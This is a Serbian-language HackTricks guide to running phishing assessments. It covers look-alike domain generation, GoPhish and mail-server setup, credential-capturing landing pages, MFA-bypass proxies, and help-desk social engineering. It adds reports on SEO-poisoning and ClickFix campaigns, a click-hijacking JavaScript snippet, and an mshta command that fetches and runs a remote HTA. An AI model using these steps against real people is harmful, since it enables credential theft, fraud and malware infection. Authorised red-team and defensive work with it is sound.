# <span class="translation-source-anchor" id="phishing-methodology"></span>Методологија фишинга

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>Методологија

1. Izviđanje žrtve
   1. Изаберите **домен жртве**.
   2. Обавите основно претраживање веба, **тражећи портале за пријаву** које жртва користи, а затим **одлучите** који ћете **имитирати**.
   3. Користите **OSINT** да бисте **пронашли адресе е-поште**.
2. Припремите окружење
   1. **Купите домен** који ћете користити за процену отпорности на фишинг
   2. **Подесите записе** повезане са услугом е-поште (SPF, DMARC, DKIM, rDNS)
   3. Подесите VPS помоћу алатке **gophish**
3. Припремите кампању
   1. Припремите **шаблон имејла**
   2. Припремите **веб-страницу** за крађу акредитива
4. Покрените кампању!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>Генеришите сличне називе домена или купите домен од поверења

### <span class="translation-source-anchor" id="domain-name-variation-techniques"></span>Технике варирања назива домена

- **Кључна реч**: Назив домена **садржи** важну **кључну реч** изворног домена (нпр. zelster.com-management.com).<sup>[[1]](#references)</sup>
- **Поддомен са цртицом**: **Тачку замените цртицом** у поддомену (нпр. www-zelster.com).
- **Нови TLD**: Исти домен са **новим TLD-ом** (нпр. zelster.org)
- **Хомоглиф**: **Замењује** слово у називу домена **словима која му визуелно наликују** (нпр. zelfser.com).


{{#ref}}
homograph-attacks.md
{{#endref}}
- **Замена места слова:** **Замењује места два слова** у називу домена (нпр. zelsetr.com).
- **Претварање у једнину/множину**: Додаје или уклања „s“ на крају назива домена (нпр. zeltsers.com).
- **Изостављање**: **Уклања једно** слово из назива домена (нпр. zelser.com).
- **Понављање:** **Понавља једно** од слова у називу домена (нпр. zeltsser.com).
- **Замена**: Као хомоглиф, али мање прикривена. Замењује једно од слова у имену домена, можда словом које се на тастатури налази близу оригиналног слова (нпр. zektser.com).
- **Поддомен**: Убаците **тачку** унутар имена домена (нпр. ze.lster.com).
- **Уметање**: **Умеће слово** у име домена (нпр. zerltser.com).
- **Недостајућа тачка**: Додајте TLD на име домена (нпр. zelstercom.com).

**Аутоматизовани алати**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**Веб-сајтови**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### <span class="translation-source-anchor" id="bitflipping"></span>Промена битова

Постоји **могућност да се неки од битова ускладиштених података или података у преносу аутоматски промени** услед различитих фактора, као што су соларне бакље, космички зраци или хардверске грешке.

Када се овај концепт **примени на DNS захтеве**, могуће је да **домен који прими DNS сервер** није исти као домен који је првобитно затражен.

На пример, промена једног бита у домену „windows.com“ може да га промени у „windnws.com“.

Нападачи могу **искористити ово тако што ће регистровати више домена насталих променом битова** који су слични домену жртве. Намера им је да преусмере легитимне кориснике на сопствену инфраструктуру.

За више информација прочитајте [https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/).<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>Куповина поузданог домена

Можете да потражите домен са истеклом регистрацијом који бисте могли да користите на [https://www.expireddomains.net/](https://www.expireddomains.net).\
Да бисте се уверили да домен са истеклом регистрацијом који намеравате да купите **већ има добар SEO** , можете да проверите како је категорисан у:

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="discovering-emails"></span>Проналажење имејл адреса

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester) (потпуно бесплатно)
- [https://phonebook.cz/](https://phonebook.cz) (потпуно бесплатно)
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

Да бисте **пронашли још** важећих имејл адреса или **проверили оне** које сте већ пронашли, можете да проверите да ли можете да их пронађете методом грубе силе на жртвиним SMTP серверима. [Овде сазнајте како да проверите/пронађете имејл адресе](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration).\
Такође, не заборавите да, ако корисници користе **неки веб-портал за приступ својој пошти**, можете да проверите да ли је рањив на **грубу силу над корисничким именима** и да искористите ту рањивост ако је то могуће.

## <span class="translation-source-anchor" id="configuring-gophish"></span>Конфигурисање GoPhish-а

### <span class="translation-source-anchor" id="installation"></span>Instalacija

Možete ga preuzeti sa [https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0)

Preuzmite ga i raspakujte u `/opt/gophish`, pa pokrenite `/opt/gophish/gophish`\
U izlazu će vam biti prikazana lozinka za administratorskog korisnika na portu 3333. Zato pristupite tom portu i upotrebite te akreditive da promenite administratorsku lozinku. Možda ćete morati da prosledite taj port lokalno:

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### <span class="translation-source-anchor" id="configuration"></span>Konfiguracija

**Konfiguracija TLS sertifikata**

Pre ovog koraka trebalo bi da ste **već kupili domen** koji ćete koristiti i da on **upućuje** na **IP adresu VPS-a** na kojem konfigurišete **gophish**.

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**Konfiguracija pošte**

Započnite instalaciju: `apt-get install postfix`

Zatim dodajte domen u sledeće datoteke:

- `/etc/postfix/virtual_domains`
- `/etc/postfix/transport`
- `/etc/postfix/virtual_regexp`

Promenite i ove promenljive u datoteci `/etc/postfix/main.cf`:

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

Na kraju promenite datoteke **`/etc/hostname`** i **`/etc/mailname`** tako da sadrže naziv vašeg domena, pa **ponovo pokrenite VPS.**

Sada napravite **DNS A zapis** za `mail.<domain>`, koji pokazuje na **IP adresu** VPS-a, i **DNS MX zapis** koji pokazuje na `mail.<domain>`

Sada da testiramo slanje imejla:

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Konfiguracija Gophish-a**

Zaustavite Gophish i konfigurišimo ga.\
Izmenite `/opt/gophish/config.json` ovako (obratite pažnju na upotrebu HTTPS-a):

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**Konfigurisanje Gophish servisa**

Da biste kreirali Gophish servis koji se može automatski pokretati i kojim se može upravljati kao servisom, napravite datoteku `/etc/init.d/gophish` sa sledećim sadržajem:

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

Dovršite konfiguraciju servisa i proverite ga tako što ćete izvršiti:

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>Konfigurisanje servera pošte i domena

### <span class="translation-source-anchor" id="wait--be-legit"></span>Sačekajte i budite legitimni

Što je domen stariji, manja je verovatnoća da će biti označen kao neželjena pošta. Zato bi trebalo da sačekate što je duže moguće (najmanje nedelju dana) pre procene fišinga. Pored toga, ako postavite stranicu koja se bavi uglednim sektorom, steći ćete bolju reputaciju.

Imajte na umu da, čak i ako morate da sačekate nedelju dana, sve možete da konfigurišete već sada.

### <span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>Konfigurisanje reverznog DNS (rDNS) zapisa

Podesite rDNS (PTR) zapis koji razrešava IP adresu VPS-a u naziv domena.

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>Zapis Sender Policy Framework (SPF)

Morate **da podesite SPF zapis za novi domen**. Ako ne znate šta je SPF zapis, [**pročitajte ovu stranicu**](../../network-services-pentesting/pentesting-smtp/index.html#spf).

Možete koristiti [https://www.spfwizard.net/](https://www.spfwizard.net) za generisanje SPF pravila (koristite IP adresu VPS mašine).

![Obrazac SPF čarobnjaka za generisanje SPF zapisa za fišing domen](<../../images/image (1037).png>)

Ovo je sadržaj koji treba postaviti u TXT zapis domena:

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>Zapis za usklađivanje, izveštavanje i potvrdu identiteta poruka zasnovan na domenu (DMARC)

Morate **da podesite DMARC zapis za novi domen**. Ako ne znate šta je DMARC zapis, [**pročitajte ovu stranicu**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc).

Morate da napravite novi DNS TXT zapis koji upućuje na ime hosta `_dmarc.<domain>` sa sledećim sadržajem:

```bash
v=DMARC1; p=none
```

### <span class="translation-source-anchor" id="domainkeys-identified-mail-dkim"></span>Pošta identifikovana ključevima domena (DKIM)

Morate **da podesite DKIM za novi domen**. Ako ne znate šta je DKIM zapis, [**pročitajte ovu stranicu**](../../network-services-pentesting/pentesting-smtp/index.html#dkim).

Ovaj vodič je zasnovan na: [https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy).<sup>[[5]](#references)</sup>

> [!TIP]
> Potrebno je da spojite obe B64 vrednosti koje generiše DKIM ključ:
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="test-your-email-configuration-score"></span>Testirajte ocenu konfiguracije e-pošte

To možete uraditi pomoću [https://www.mail-tester.com/](https://www.mail-tester.com)\
Samo pristupite stranici i pošaljite imejl na adresu koju vam daju:

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

Možete i da **proverite konfiguraciju e-pošte** tako što ćete poslati imejl na `check-auth@verifier.port25.com` i **pročitati odgovor** (za ovo ćete morati da **otvorite** port **25** i pogledate odgovor u datoteci _/var/mail/root_ ako imejl šaljete kao root).\
Proverite da li ste prošli sve testove:

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

Možete i da pošaljete **poruku na Gmail nalog koji kontrolišete**, pa da proverite **zaglavlja imejla** u prijemnom sandučetu na Gmailu; `dkim=pass` treba da bude prisutan u polju zaglavlja `Authentication-Results`.

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>Uklanjanje sa Spamhouse crne liste

Stranica [www.mail-tester.com](https://www.mail-tester.com) može da vam kaže da li je vaš domen blokiran na Spamhouseu. Zahtev za uklanjanje domena/IP adrese možete podneti ovde: ​[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>Uklanjanje sa Microsoftove crne liste

​​Zahtev za uklanjanje domena/IP adrese možete podneti na [https://sender.office.com/](https://sender.office.com).

## <span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>Kreiranje i pokretanje GoPhish kampanje

### <span class="translation-source-anchor" id="sending-profile"></span>Profil za slanje

- Podesite **naziv radi prepoznavanja** profila pošiljaoca
- Odlučite sa kog naloga ćete slati fišing imejlove. Predlozi: _noreply, support, servicedesk, salesforce..._
- Možete ostaviti korisničko ime i lozinku praznim, ali obavezno označite Ignore Certificate Errors

![Kreiranje i pokretanje GoPhish kampanje — profil za slanje: Možete ostaviti korisničko ime i lozinku praznim, ali obavezno označite Ignore Certificate Errors](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> Preporučuje se da koristite funkciju „**Send Test Email**“ kako biste proverili da li sve funkcioniše.\
> Preporučio bih da **pošaljete probne imejlove na adrese za jednokratnu poštu** kako biste izbegli da budete stavljeni na crnu listu tokom testiranja.

### <span class="translation-source-anchor" id="email-template"></span>Šablon imejla

- Unesite **naziv po kom ćete prepoznati** šablon
- Zatim unesite **naslov** (nešto uobičajeno, što biste očekivali da pročitate u regularnom imejlu)
- Obavezno označite „**Add Tracking Image**“
- Napišite **šablon imejla** (možete koristiti promenljive kao u sledećem primeru):

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

Imajte na umu da se **radi povećanja verodostojnosti imejla** preporučuje korišćenje potpisa iz nekog imejla klijenta. Predlozi:

- Pošaljite imejl na **nepostojeću adresu** i proverite da li odgovor sadrži potpis.
- Pronađite **javne imejl adrese** , poput info@ex.com, press@ex.com ili public@ex.com, pošaljite im imejl i sačekajte odgovor.
- Pokušajte da kontaktirate neku **pronađenu važeću** imejl adresu i sačekajte odgovor

![Profil za slanje — šablon imejla: Pokušajte da kontaktirate neku pronađenu važeću imejl adresu i sačekajte odgovor](<../../images/image (80).png>)

> [!TIP]
> Šablon imejla omogućava i **dodavanje datoteka kao priloga**. Ako želite i da ukradete NTLM izazove pomoću posebno pripremljenih datoteka/dokumenata, [pročitajte ovu stranicu](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md).

### <span class="translation-source-anchor" id="landing-page"></span>Odredišna stranica

- Unesite **naziv**
- **Napišite HTML kôd** veb-stranice. Imajte na umu da možete i da **uvezete** veb-stranice.
- Označite **Capture Submitted Data** i **Capture Passwords**
- Podesite **preusmeravanje**

![Šablon imejla — odredišna stranica: Označite Capture Submitted Data i Capture Passwords](<../../images/image (826).png>)

> [!TIP]
> Obično ćete morati da izmenite HTML kôd stranice i obavite nekoliko lokalnih testova (možda koristeći Apache server) **dok ne budete zadovoljni rezultatom.** Zatim unesite taj HTML kôd u polje.\
> Imajte na umu da, ako treba da **koristite neke statičke resurse** za HTML (možda neke CSS i JS stranice), možete ih sačuvati u _**/opt/gophish/static/endpoint**_ a zatim im pristupiti preko _**/static/\<filename>**_

> [!TIP]
> Za preusmeravanje možete **preusmeriti korisnike na legitimnu glavnu veb-stranicu** žrtve ili ih, na primer, preusmeriti na _/static/migration.html_ , dodati **točkić za učitavanje (**[**https://loading.io/**](https://loading.io)**) na 5 sekundi, a zatim prikazati poruku da je proces uspešno završen**.

### <span class="translation-source-anchor" id="users--groups"></span>Korisnici i grupe

- Unesite naziv
- **Uvezite podatke** (imajte na umu da su vam za korišćenje predloška u ovom primeru potrebni ime, prezime i adresa e-pošte svakog korisnika)

![Odredišna stranica – Korisnici i grupe: Uvezite podatke (imajte na umu da su vam za korišćenje predloška u ovom primeru potrebni ime, prezime i adresa e-pošte svakog korisnika)](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>Kampanja

Na kraju kreirajte kampanju tako što ćete izabrati naziv, predložak e-pošte, odredišnu stranicu, URL adresu, profil za slanje i grupu. Imajte na umu da će URL adresa biti veza poslata žrtvama.

Imajte na umu da **profil za slanje omogućava slanje probne e-poruke kako biste videli kako će izgledati konačna fišing e-poruka**:

![Korisnici i grupe – Kampanja: Imajte na umu da profil za slanje omogućava slanje probne e-poruke kako biste videli kako će izgledati konačna fišing e-poruka](<../../images/image (192).png>)

Kada sve bude spremno, samo pokrenite kampanju!

## <span class="translation-source-anchor" id="website-cloning"></span>Kloniranje veb-sajta

Ako iz bilo kog razloga želite da klonirate veb-sajt, posetite sledeću stranicu:


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="c2-gated-certificate-repair-lure-on-a-compromised-site"></span>Mamac za popravku sertifikata pod C2 kontrolom na kompromitovanom sajtu

Ubrizgani JavaScript na legitimnom sajtu može da ograniči mamac tipa „watering hole“ na posetioce koji koriste Windows i predviđeni host, a zatim da proveri operatorsku krajnju tačku pre nego što zameni stranicu. U jednom zabeleženom toku, `GET /image-check?t=<datetime>` je omogućio serveru da bira posetioce prema IP adresi i geolokaciji: **HTTP 200 je prikazivao pravu stranicu**, dok je izostanak odgovora doveo do toga da je zameni lokalizovano lažno Chrome upozorenje o sertifikatu. Ovo je zamena stranice na strani klijenta, a ne TLS greška pregledača; grana u kojoj C2 nije dostupan predstavlja mamac, pa neuspešna provera ne ostavlja stranicu neizmenjenom.<sup>[[16]](#references)</sup>

Dugme **Instaliraj sertifikat** u upozorenju slalo je `POST /report-url` sa JSON-om koji sadrži `window.location.href` i pokretalo preuzimanje MSI-ja. I dalje je bilo potrebno da korisnik pokrene instalacioni program. Nakon izvršavanja, backdoor je slao `/register-ip`; server je potom prilikom narednih poseta tom hostu mogao da vrati odgovor za normalnu stranicu. Tri zahteva razlikuju izbor posetilaca, klik i izvršavanje; samo preuzimanje ne dokazuje da je instalacioni program pokrenut.<sup>[[16]](#references)</sup>

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>Dokumenti i datoteke sa ubačenim zadnjim vratima

U nekim fišing procenama (uglavnom za Red timove) možda ćete želeti i da **pošaljete datoteke koje sadrže neku vrstu zadnjih vrata** (možda C2, a možda samo nešto što će pokrenuti autentifikaciju).\
Na sledećoj stranici pogledajte nekoliko primera:


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>Fišing MFA-a

### <span class="translation-source-anchor" id="via-proxy-mitm"></span>Preko posredničkog MitM-a

Prethodni napad je prilično domišljat jer oponašate pravu veb-stranicu i prikupljate podatke koje unese korisnik. Nažalost, ako korisnik nije uneo ispravnu lozinku ili ako je aplikacija koju ste oponašali podešena za 2FA, **ovi podaci vam neće omogućiti da se predstavljate kao prevareni korisnik**.

Tu su korisni alati poput [**evilginx2**](https://github.com/kgretzky/evilginx2), [**CredSniper**](https://github.com/ustayready/CredSniper) i [**muraena**](https://github.com/muraenateam/muraena). Ovaj alat vam omogućava da izvedete napad nalik MitM napadu. U osnovi, napad funkcioniše na sledeći način:

1. Oponašate **obrazac za prijavu** sa prave veb-stranice.
2. Korisnik **šalje** svoje **akreditive** na vašu lažnu stranicu, a alat ih šalje pravoj veb-stranici i **proverava da li akreditivi funkcionišu**.
3. Ako je nalog podešen za **2FA**, MitM stranica će zatražiti 2FA, a čim ga **korisnik unese** , alat će ga poslati pravoj veb-stranici.
4. Kada se korisnik autentifikuje, vi ćete kao napadač **prikupiti akreditive, 2FA kod, kolačić i sve informacije** iz svake interakcije tokom koje alat izvodi MitM napad.

### <span class="translation-source-anchor" id="via-vnc"></span>Preko VNC-a

Šta ako biste umesto **slanja žrtve na zlonamernu stranicu** koja izgleda isto kao original, poslali žrtvu na **VNC sesiju sa pregledačem povezanim sa stvarnom veb-stranicom**? Moći ćete da vidite šta radi, ukradete lozinku, korišćeni MFA, kolačiće...\
To možete da uradite pomoću [**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC).<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="detecting-the-detection"></span>Otkrivanje otkrivanja

Očigledno, jedan od najboljih načina da saznate da li ste otkriveni jeste da **potražite svoj domen na crnim listama**. Ako se nalazi na njima, to znači da je vaš domen na neki način označen kao sumnjiv.\
Jednostavan način da proverite da li se vaš domen nalazi na nekoj crnoj listi jeste da koristite [https://malwareworld.com/](https://malwareworld.com)

Međutim, postoje i drugi načini da saznate da li **žrtva aktivno traži sumnjive fišing aktivnosti u divljini** , kao što je objašnjeno u:


{{#ref}}
detecting-phising.md
{{#endref}}

Možete **kupiti domen sa veoma sličnim nazivom** domenu žrtve **i/ili generisati sertifikat** za **poddomen** domena koji kontrolišete, **koji sadrži** **ključnu reč** iz domena žrtve. Ako **žrtva** ostvari bilo kakvu **DNS ili HTTP interakciju** sa njima, znaćete da **aktivno traži** sumnjive domene i moraćete da budete veoma prikriveni.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evaluate-the-phishing"></span>Procenite fišing

Koristite [**Phishious** ](https://github.com/Rices/Phishious)da procenite da li će vaša e-poruka završiti u fascikli za neželjenu poštu, biti blokirana ili uspešno isporučena.

## <span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>Kompromitovanje identiteta uz intenzivnu podršku (resetovanje MFA preko službe za podršku)

Savremene grupe za upade sve češće u potpunosti zaobilaze mamce u e-pošti i **neposredno ciljaju tok rada službe za podršku / oporavka identiteta** kako bi zaobišle MFA.  Napad se u potpunosti oslanja na postojeće alate: čim napadač preuzme važeće akreditive, prelazi na druge sisteme koristeći ugrađene administrativne alate – nije potreban zlonamerni softver.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="attack-flow"></span>Tok napada
1. Izviđanje žrtve 
   * Prikupljanje ličnih i poslovnih podataka sa LinkedIn-a, iz curenja podataka, sa javnih GitHub repozitorijuma itd.  
   * Identifikujte naloge visoke vrednosti (rukovodioce, IT osoblje, finansije) i utvrdite **tačan postupak službe za podršku** za resetovanje lozinke / MFA.
2. Socijalni inženjering u realnom vremenu  
   * Pozovite službu za podršku telefonom, preko Teams-a ili četa, predstavljajući se kao meta (često uz **lažirani ID pozivaoca** ili **klonirani glas**).  
   * Prezentujte prethodno prikupljene lične podatke radi prolaska provere identiteta zasnovane na znanju.  
   * Ubedite službenika da **resetuje MFA tajnu** ili izvrši **SIM zamenu** registrovanog broja mobilnog telefona.
3. Neposredne radnje nakon pristupa (≤60 min u stvarnim slučajevima)  
   * Obezbedite početni pristup putem bilo kog veb SSO portala.  
   * Izlistajte AD / AzureAD pomoću ugrađenih alata (bez ispuštanja izvršnih datoteka):
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * Латерално кретање помоћу **WMI**-ја, **PsExec**-а или легитимних **RMM** агената који су већ на листи дозвољених у окружењу.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Откривање и ублажавање ризика
* Опоравак идентитета преко службе за подршку третирајте као **операцију са привилегованим приступом** – захтевајте додатну проверу идентитета и одобрење менаџера.
* Примените правила за **откривање и реаговање на претње идентитету (ITDR)** / **UEBA** која шаљу упозорење на:  
  * Промену MFA методе + аутентификацију са новог уређаја / са нове географске локације.  
  * Тренутно подизање привилегија истог налога (корисник-→-администратор).  
* Снимајте позиве служби за подршку и захтевајте **повратни позив на већ регистровани број** пре било каквог ресетовања.
* Примените **приступ Just-In-Time (JIT) / управљање привилегованим приступом** како ресетовани налози **не би** аутоматски наследили токене са високим привилегијама.

---

## <span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>Обмањивање на великој скали – SEO тровање и кампање „ClickFix“
Криминалне групе које користе комерцијално доступне алате надокнађују трошкове циљаних операција масовним нападима, претварајући **претраживаче и огласне мреже у канал за испоруку**.<sup>[[6]](#references)</sup>

1. **SEO тровање / злонамерно оглашавање** гура лажни резултат, попут `chromium-update[.]site`, на врх спонзорисаних резултата претраге.
2. Жртва преузима мали **учитавач прве фазе** (често JS/HTA/ISO). Примери које је уочио Unit 42:
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
3. Учитавач ексфилтрира колачиће прегледача и базе података са акредитивима, а затим преузима **тихи учитавач** који *у реалном времену* одлучује да ли ће применити:
   * RAT (нпр. AsyncRAT, RustDesk)
   * рансомвер / брисач података
   * компоненту за одржавање присуства (кључ Run у регистру + планирани задатак)

### <span class="translation-source-anchor" id="hardening-tips"></span>Савети за ојачавање безбедности
* Блокирајте новорегистроване домене и примените **напредно филтрирање DNS-а / URL-ова** и на *огласима у резултатима претраге* и у е-пошти.
* Ограничите инсталацију софтвера на потписане MSI / пакете из продавнице и смерницама забраните извршавање `HTA`, `ISO` и `VBS` датотека.
* Надгледајте прегледаче који покрећу инсталационе програме као подређене процесе:
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* Тражите LOLBins које учитавачи прве фазе често злоупотребљавају (нпр. `regsvr32`, `curl`, `mshta`).

### <span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>Отмица клика на дугме за преузимање уз преусмеравање преко TDS-а
Неки лажни портали за софтвер остављају видљиви атрибут за преузимање `href` усмерен на **прави** GitHub/release URL, али JavaScript-ом отимају **прву** интеракцију корисника и уместо тога усмеравају жртву кроз ланац **система за дистрибуцију саобраћаја (TDS)** .<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

Кључне одлике:
- Кука се обично покреће у **фази хватања** (`true`) на `document`, па се активира пре руковалаца сајта.
- Chrome често користи `mousedown` уместо `click` да би преусмеравање остало повезано са важећим **корисничким гестом** и олакшало заобилажење блокатора искачућих прозора.
- Неке варијанте унапред отварају `about:blank` или генеришу кликове `<a target="_blank">` и тек касније додељују TDS URL.
- Ограничења на страни прегледача обично се чувају у `localStorage`, па **први клик** може да доведе до малвера, док се освежавања/поновни покушаји преусмеравају на безопасну везу која је видљива кориснику.
- TDS може да филтрира на основу упућивача, домена уласка, GEO-а, отиска прегледача/уређаја, провере VPN-а/дата-центра, контекста клика и бројача по сесији, због чега поновљена репродукција аналитичара није детерминистичка.

Предлози за одбрану:
- Упоредите **приказани** `href` са **стварним** циљем навигације који се генерише у тренутку клика.
- Потражите руковаоце `document.addEventListener(..., true)` који позивају и `preventDefault()` и `stopImmediatePropagation()` око `window.open`, `about:blank` или синтетичких кликова на сидра.
- Групе новорегистрованих домена за преузимање софтвера који сви учитавају исту CloudFront/JS фазу третирајте као снажан показатељ SEO тровања/TDS обрасца.

### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>ClickFix са лажних страница за верификацију + преузимања LOLBAS-а која изгледају као архиве
Неке гране TDS-а завршавају се лажном страницом за верификацију (у стилу Cloudflare/IUAM) која жртви налаже да покрене поуздану Windows бинарну датотеку, као што је:<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notes:
- `mshta.exe` извршава **HTA/VBScript на почетку одговора**, чак и ако URL представља датотеку као `.7z` архиву; додати архивски подаци могу бити чиста обмана.
